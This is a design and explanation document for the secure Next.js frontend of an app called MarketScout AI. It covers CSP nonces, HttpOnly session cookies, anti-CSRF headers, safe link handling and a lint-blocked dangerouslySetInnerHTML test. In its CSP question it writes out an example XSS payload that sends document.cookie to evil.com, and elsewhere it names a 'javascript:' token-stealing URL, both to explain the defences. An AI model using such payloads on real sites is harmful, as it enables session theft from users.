# Phase 10: Executive Next.js App Router UI & Secure Frontend Architecture

## 1. Plain-English Walkthrough: How Phase 10 Works

Phase 10 provides the executive web interface for MarketScout AI. It is built as a single-origin Next.js 15 App Router application with React 19, TypeScript, Tailwind CSS, TanStack Query, and Recharts.

The frontend operates under a strict "zero-trust client" architecture designed to satisfy threat mitigations **C3**, **C5**, and **E1**:
1. **Single-Origin Proxying & Session Authentication:**
   - In production (behind Caddy) and in development (via `next.config.ts` rewrites), browser traffic remains strictly on one origin (`APP_ORIGIN`).
   - Requests to `/api/*` are reverse-proxied to the backend at `http://localhost:8080/api/*`.
   - The browser never handles raw bearer tokens or credentials in JavaScript. The session token resides exclusively in an `HttpOnly`, `SameSite=Lax` cookie (`ms_session` or `__Host-ms_session`).
   - Every fetch request issued by `src/lib/api/client.ts` specifies `credentials: 'include'` and sends `X-Requested-With: marketscout` to defend against cross-site request forgery and origin tampering.
2. **Per-Request CSP Nonce & Security Headers:**
   - Next.js edge `middleware.ts` intercepts all document requests, generates a cryptographically random base64 nonce using Web Crypto `crypto.getRandomValues(new Uint8Array(16))`, and constructs a Content Security Policy (CSP).
   - Scripts are strictly restricted to `'self'` and `'nonce-<nonce>'`. Inline scripts injected by attackers or third parties will not execute.
   - Headers specified in Section 9.3 are enforced on every response: `Strict-Transport-Security`, `X-Content-Type-Options: nosniff`, `Referrer-Policy: no-referrer`, `Permissions-Policy`, and `Cross-Origin-Opener-Policy: same-origin`.
3. **Strict Text-Node Rendering (Anti-XSS):**
   - Untrusted scraped content (competitor names, tier names, feature bullets, summary text) is strictly rendered as native React children (`{text}`). React escapes all HTML characters by default into plain text nodes.
   - The ESLint configuration sets `"react/no-danger": "error"`, forbidding `dangerouslySetInnerHTML` across the entire codebase.
   - Links to monitored target pages are strictly checked by `isSafeHttpsUrl`: only strings starting with `https://` are rendered as clickable anchors, with mandatory `rel="noopener noreferrer"` and `target="_blank"`. Any `javascript:`, `data:`, or `http:` URLs are rendered as inert text.
4. **Role-Aware UI & Demo Workspace Banner:**
   - The user context (`useAuth`) exposes the user's role (`ADMIN` or `VIEWER`) and whether their workspace is a demo workspace (`user.demoWorkspace`).
   - Mutating action triggers (Scan Now, Add/Delete Competitor, Add/Delete URL, Accept/Dismiss Review, Add/Edit Channel, Add Member) are hidden or disabled for `VIEWER` and demo users.
   - When `user.demoWorkspace === true`, an amber banner is prominently anchored to the top of the viewport informing the user they are viewing sample data.
5. **The Five Executive Screens:**
   - **Login (`/login`):** Email and password form, RFC 7807 generic error handling, and a "Try the demo" one-click button.
   - **Watchlist (`/watchlist`):** Monitored competitors and URLs, color-coded status pills (`SUCCESS`, `UNCHANGED`, `BLOCKED_BY_WAF`, etc.), async scan trigger with 2-second polling of `GET /jobs/{id}` and automatic `429` cooldown handling.
   - **Changes (`/changes`):** Severity-filtered, cursor-paginated change feed. Selecting an event opens the side-by-side Before/After diff viewer with `BigDecimal` deltas formatted in green/red, added/removed features, anomaly badges, and one-click Accept/Dismiss review controls for `ADMIN`.
   - **Dashboard (`/dashboard`):** 4 KPI summary cards, side-by-side pricing matrix in native currencies, and a Recharts step-line chart plotting competitor pricing trends across `ENTRY`, `MID`, and `TOP` tiers.
   - **Alerts (`/alerts`):** Webhook channels with masked URLs (e.g., `hooks.slack.com/****abcd`), minimum severity selectors, and rate-limited test message triggers.
   - **Team (`/team`):** Member list, invite modal with one-time generated password, and delete controls.

---

## 2. Three Riskiest Files Explained Block by Block

### 1. `frontend/middleware.ts`
This file runs on the Next.js edge runtime for every incoming HTTP request.

```typescript
// Block 1: Per-request Cryptographic Nonce Generation
const nonceBuffer = new Uint8Array(16);
crypto.getRandomValues(nonceBuffer);
const nonce = btoa(String.fromCharCode(...nonceBuffer));
```
- **Why this exists:** To prevent Cross-Site Scripting (XSS), script execution must be locked down. A fresh 128-bit cryptographically secure random value is generated for every single page request. Even if an attacker injects a `<script>` tag into the DOM, the browser will refuse to run it because the attacker cannot predict the server-generated per-request nonce.

```typescript
// Block 2: Strict CSP Header Formulation
const cspHeader = `
  default-src 'self';
  script-src 'self' 'nonce-${nonce}';
  style-src 'self' 'unsafe-inline';
  img-src 'self' data:;
  connect-src 'self';
  frame-ancestors 'none';
  base-uri 'none';
  form-action 'self';
`.replace(/\s{2,}/g, ' ').trim();
```
- **Why this exists:** Enforces Section 9.3 of the build plan:
  - `default-src 'self'` prevents loading unauthorized external assets.
  - `frame-ancestors 'none'` prevents clickjacking by ensuring MarketScout AI cannot be embedded inside an `<iframe>`.
  - `base-uri 'none'` prevents `<base>` tag injection from rewriting relative URLs.
  - `connect-src 'self'` ensures the frontend only makes fetch/XHR requests to its own origin.

```typescript
// Block 3: Security Response Headers & Session Redirect
const response = isAuthPage || hasSession
  ? NextResponse.next({ request: { headers: requestHeaders } })
  : NextResponse.redirect(new URL('/login', request.url));

response.headers.set('Content-Security-Policy', cspHeader);
response.headers.set('Strict-Transport-Security', 'max-age=63072000; includeSubDomains');
response.headers.set('X-Content-Type-Options', 'nosniff');
response.headers.set('Referrer-Policy', 'no-referrer');
response.headers.set('Permissions-Policy', 'camera=(), microphone=(), geolocation=()');
response.headers.set('Cross-Origin-Opener-Policy', 'same-origin');
```
- **Why this exists:** The middleware checks for `ms_session` or `__Host-ms_session` cookies. If absent and the user is visiting a protected route, they are cleanly redirected to `/login`. Furthermore, every response exiting the server is stamped with all required security headers before reaching the browser.

---

### 2. `frontend/src/lib/api/client.ts`
This is the unified API client used by every hook and service call in the frontend application.

```typescript
// Block 1: Strict Same-Origin & Anti-CSRF Header Defaults
const response = await fetch(fullUrl, {
  ...init,
  headers: {
    'Content-Type': 'application/json',
    'X-Requested-With': 'marketscout',
    ...init.headers,
  },
  credentials: 'include',
});
```
- **Why this exists:** 
  - `fullUrl` always starts with `/api/v1/...`, keeping requests on the same origin and letting the reverse proxy handle routing.
  - `credentials: 'include'` instructs the browser to attach the `HttpOnly` session cookie automatically.
  - `X-Requested-With: marketscout` is an anti-CSRF custom header. Cross-origin HTML forms cannot set custom headers without triggering a CORS preflight that our backend rejects.
  - Tokens are never stored in `localStorage` or `sessionStorage`, completely neutralizing token theft via JavaScript memory inspection or XSS.

```typescript
// Block 2: RFC 7807 Problem Details Parsing
if (!response.ok) {
  let problem: ApiProblem | undefined;
  try {
    problem = await response.json();
  } catch {
    // Non-JSON or upstream proxy error
  }
  const status = response.status;
  const message = problem?.detail || problem?.title || `Request failed with status ${status}`;
  const code = problem?.code || `HTTP_${status}`;
  throw new ApiError(message, status, code, problem);
}
```
- **Why this exists:** The backend outputs standardized RFC 7807 problem objects (`code`, `title`, `detail`, `status`). The client parses these structured errors into strongly typed `ApiError` instances so UI components can display contextual, friendly messages (e.g., `URL_BLOCKED`, `LIMIT_EXCEEDED`, `SCAN_COOLDOWN`).

---

### 3. `frontend/src/components/changes/DiffViewer.tsx`
This component renders the side-by-side Before/After comparison of price changes, feature additions/removals, and anomalies.

```typescript
// Block 1: Strict Plain-Text Rendering of Scraped Text
<h2 className="text-xl font-bold text-slate-900">
  {detail.competitorName}
</h2>
<p className="mt-1 text-sm text-slate-600">
  {detail.summaryText}
</p>
```
- **Why this exists:** Competitor names, tier names, and summary texts originate from scraped external competitor websites or LLM extractions. Under Rule **E1** and Rule **S5**, scraped text is untrusted. By rendering variables directly inside JSX text expressions without any HTML decoding, React automatically escapes `<script>`, `<img>`, or attribute injection vectors into benign text nodes.

```typescript
// Block 2: Safe External Link Enforcement
{isSafeHttpsUrl(detail.url) ? (
  <a
    href={detail.url}
    target="_blank"
    rel="noopener noreferrer"
    className="inline-flex items-center gap-1.5 text-xs font-medium text-teal-600 hover:text-teal-700"
  >
    <span>View monitored page</span>
    <ExternalLink className="h-3.5 w-3.5" />
  </a>
) : (
  <span className="text-xs text-slate-400">URL unavailable</span>
)}
```
- **Why this exists:** If an adversary manipulated a URL to `javascript:stealToken()` or `data:text/html,...`, clicking it could compromise the user. `isSafeHttpsUrl()` requires the URL to strictly parse as `https://`. Furthermore, `rel="noopener noreferrer"` prevents tab-nabbing where the opened page gains access to `window.opener`.

```typescript
// Block 3: Deterministic Price Delta Coloring & Sign Handling
const isPositive = delta > 0;
const isNegative = delta < 0;
const deltaClass = isPositive
  ? 'text-red-700 bg-red-50' // Price increase for a competitor is usually red/negative for the customer
  : isNegative
    ? 'text-emerald-700 bg-emerald-50' // Price drop is green
    : 'text-slate-600 bg-slate-50';
```
- **Why this exists:** The UI displays the exact `BigDecimal` numeric difference and percentage computed deterministically by the backend. The UI never parses or alters the monetary calculation, preventing floating-point precision corruption.

---

## 3. Explain-It-Back Questions & Break-It-On-Purpose Verification

### Question 1: Why `httpOnly` cookie over `localStorage`?
**Answer:**
Tokens stored in `localStorage` or `sessionStorage` are fully accessible to any JavaScript running in the browser context (`window.localStorage.getItem(...)`). If any third-party script, dependency, or XSS flaw executes code on the origin, it can instantly exfiltrate the token to an external server.
By contrast, cookies marked `HttpOnly` are strictly forbidden from being read or written by client-side JavaScript (`document.cookie` cannot see or modify them). The browser handles attaching the cookie automatically on same-origin HTTP requests, making token exfiltration via client-side script execution impossible.

### Question 2: What does CSP nonce stop?
**Answer:**
A CSP script nonce (`script-src 'nonce-<random>'`) stops unauthorized inline script execution and XSS payload delivery.
Even if an attacker manages to inject `<script>fetch('https://evil.com/steal?data=' + document.cookie)</script>` into the DOM, the browser inspects the `<script>` tag before execution. If the tag lacks the exact cryptographically random nonce generated by the server for that specific HTTP response, the browser blocks and drops the script immediately. Because the nonce is unpredictable and changes on every HTTP request, an attacker cannot hardcode a valid nonce into their injected payload.

### Question 3: Why is hiding buttons not security?
**Answer:**
Hiding or disabling buttons in the UI (e.g., hiding the "Scan Now" or "Delete" button when `user.role === 'VIEWER'`) is purely a **user experience** affordance to prevent confusion. It is **not** an access control boundary.
Any user with browser developer tools or a terminal can issue a direct HTTP request (`fetch('/api/v1/competitors/1', { method: 'DELETE' })`). Real security exists exclusively at the server boundary: Spring Security `@PreAuthorize("hasRole('ADMIN')")`, tenant isolation checking `workspaceId`, and database transactions that verify authorization before executing mutations.

---

### Break-It-On-Purpose Verification
- **Scenario:** Render a competitor name or summary using `dangerouslySetInnerHTML`:
  ```tsx
  <div dangerouslySetInnerHTML={{ __html: detail.competitorName }} />
  ```
- **Result:**
  Running `npm run lint` immediately halts with a fatal ESLint error:
  ```text
  error: Dangerous property 'dangerouslySetInnerHTML' found  react/no-danger
  ```
  The build fails and cannot pass CI, guaranteeing that unescaped HTML injection is blocked at the static analysis stage.
